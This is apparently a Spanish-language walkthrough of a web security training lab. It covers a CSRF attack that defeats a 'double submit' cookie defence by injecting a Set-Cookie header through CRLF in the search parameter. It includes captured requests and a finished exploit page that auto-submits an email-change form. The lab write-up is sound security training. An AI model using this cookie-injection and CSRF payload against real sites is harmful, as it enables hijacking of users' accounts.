## Lab: 
Lab: CSRF where token is duplicated in cookie

# Objetivo y vulnerabilidad:
This lab's email change functionality is vulnerable to CSRF. It attempts to use the insecure "double submit" CSRF prevention technique.
To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.
redentials: wiener:peter

# Herramientas:
-Burp Suite (Proxy y Repeater).

## Paso a paso
Primero que nada nos logueamos con las credenciales dadas por el ejercicio...
Tenemmos que encontrar un token duplicado o algo por el estilo
cambiamos el correo para ver que podemos interceptar:    probando@gmail.com

En esta petición, el csrf aparece 2 veces:
A principio:
POST /my-account/change-email HTTP/2
Host: 0ab000360350073980dc03d400ad008c.web-security-academy.net
Cookie: csrf=lWcThpNQMRV3Kk9P7LWiD9UqbW59F45t; session=qlqxUHlNoUKAm3BI0rbhAdAApIgJXwNE
Content-Length: 64


 y al final:
email=probando%40gmail.com&csrf=lWcThpNQMRV3Kk9P7LWiD9UqbW59F45t

Si cambiamos ambos valores que sucede? Es aceptado un cambio de correo (aceptado.png)
Entonces nos queda el buscador y debemos solucionar algo de la cookie, ya que es el otro parámetro, lo usamos con la búsqueda "que hay aca" e interceptamos:

GET /?search=que+hay+aca HTTP/2
Host: 0ab000360350073980dc03d400ad008c.web-security-academy.net
Cookie: csrf=lWcThpNQMRV3Kk9P7LWiD9UqbW59F45t; session=qlqxUHlNoUKAm3BI0rbhAdAApIgJXwNE

y devuelve:
HTTP/2 200 OK
Set-Cookie: LastSearchTerm=que hay aca; Secure; HttpOnly
Content-Type: text/html; charset=utf-8

OBSERVACIÓN: Es el mismo csrf todavía... y tenemos una cookie: LastSearchTerm=que hay aca.
Entonces podríamos probar el repetidor con:


GET /?search=/?search=123%3b%20Secure%3b%20HttpOnly%0d%0aSet-Cookie:%20csrf=myboguscsrf%3b%20SameSite=None HTTP/2
Host: 0ab000360350073980dc03d400ad008c.web-security-academy.net
Cookie: csrf=nooo; session=qlqxUHlNoUKAm3BI0rbhAdAApIgJXwNE
--------------------------------------------------------------------
HTTP/2 200 OK
Set-Cookie: LastSearchTerm=/?search=123; Secure; HttpOnly
Set-Cookie: csrf=myboguscsrf; SameSite=None; Secure; HttpOnly
Content-Type: text/html; charset=utf-8

Podemos entonces urilizar este body desde el exploit server:

<form method="POST" action="https://0ab000360350073980dc03d400ad008c.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="test123@gmail.com">
    <input type="hidden" name="csrf" value="myboguscsrf">
</form>

<img src="https://0ab000360350073980dc03d400ad008c.web-security-academy.net/?search=123%3b%20Secure%3b%20HttpOnly%0d%0aSet-Cookie:%20csrf=myboguscsrf%3b%20SameSite=None" onerror="document.forms[0].submit()">


## Resultado
Congratulations, you solved the lab!


